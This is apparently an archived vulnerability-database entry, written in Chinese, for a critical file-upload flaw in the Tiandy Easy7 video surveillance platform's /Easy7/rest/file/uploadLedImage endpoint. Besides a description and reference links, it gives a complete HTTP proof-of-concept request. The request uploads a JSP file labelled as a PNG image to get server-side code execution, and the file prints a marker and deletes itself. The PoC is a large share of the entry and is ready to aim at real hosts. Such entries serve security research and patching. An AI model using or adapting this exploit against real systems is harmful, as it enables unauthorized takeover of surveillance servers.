---
title: 天地伟业Easy7 /Easy7/rest/file/uploadLedImage 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/iSDjct4zUVnwwbUocJa9sL9AMw-Vv-MMLsOZlEI8LDdpjg7l0gPFAYr4kRz-qJktWR3FwxwdsiMtcFv3Sot7ANfIJUZc_-UXUVOVWznnKw20yQejVkNfG6CNshQ
references:
- https://mrxn.net/jswz/easy7-rest-file-uploadLedImage-rce.html
- https://ddpoc.com/DVB-2026-11157.html
- https://cve.imfht.com/detail/CVE-2026-4221
- https://www.ddpoc.com/DVB-2024-6710.html
- https://mrxn.net/jswz/easy7-rest-file-uploadFile-rce.html
- https://github.com/Mr-xn/Penetration_Testing_POC
---

# 天地伟业Easy7 /Easy7/rest/file/uploadLedImage 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iSDjct4zUVnwwbUocJa9sL9AMw-Vv-MMLsOZlEI8LDdpjg7l0gPFAYr4kRz-qJktWR3FwxwdsiMtcFv3Sot7ANfIJUZc_-UXUVOVWznnKw20yQejVkNfG6CNshQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

天地伟业Easy7是由天地伟业技术有限公司推出的一款安防视频监控管理平台，提供视频监控设备接入、管理、播放、录像、存储、回放等核心功能，广泛应用于平安城市、智慧交通、金融安防、教育监控、司法监狱等安防场景。该系统支持多种视频设备接入，提供Web管理平台和移动端应用。天地伟业Easy7的 /Easy7/rest/file/uploadLedImage 接口存在文件上传漏洞，攻击者可通过构造恶意jsp文件上传到服务器，获取服务器系统权限。

## PoC

```http
POST /Easy7/rest/file/uploadLedImage?objId=1&width=0&height=0 HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary
Content-Length: 270
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:101.0) Gecko/20100101 Firefox/101.0
Connection: close
Accept-Encoding: gzip

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="1.jsp"
Content-Type: image/png

<%out.println("3CmvBVRAQKl05ZYUV4Tdw4BG0ID");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
------WebKitFormBoundary--
```

独立文件：[`pocs/2026/2026_天地伟业easy7-easy7-rest-file-uploadledimage-文件上传漏洞.http`](../../pocs/2026/2026_天地伟业easy7-easy7-rest-file-uploadledimage-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/easy7-rest-file-uploadLedImage-rce.html
- https://ddpoc.com/DVB-2026-11157.html
- https://cve.imfht.com/detail/CVE-2026-4221
- https://www.ddpoc.com/DVB-2024-6710.html
- https://mrxn.net/jswz/easy7-rest-file-uploadFile-rce.html
- https://github.com/Mr-xn/Penetration_Testing_POC
